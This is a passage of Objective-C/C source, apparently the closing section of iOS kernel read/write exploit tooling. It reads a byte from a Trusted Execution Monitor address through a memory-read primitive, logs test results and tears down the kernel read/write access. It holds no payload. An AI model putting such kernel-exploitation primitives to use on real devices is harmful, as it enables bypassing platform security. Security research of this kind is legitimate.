              P1z9LogState("after-postexec", txmAS, procRO, selfProc);
              break;
          }
          usleep(100000);
      }

      uint8_t abEnd = 0; TXMP1Read(txmAS + 0x30, &abEnd, 1);
      TXMP1_LOG(@"P1Z10 loop finished ranTests=%d final allowByte=%u", ranTests, abEnd);
      if (krw_duo_worker_io_quarantined()) {
          TXMP1_LOG(@"RemoteCall quarantined; parking forever");
          for (;;) sleep(3600);
      }
      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d v1z10 allowByte=%u ranTests=%d", ds, abEnd, ranTests);
      finish(ds == KRWStatusOK && ranTests);
    });
}
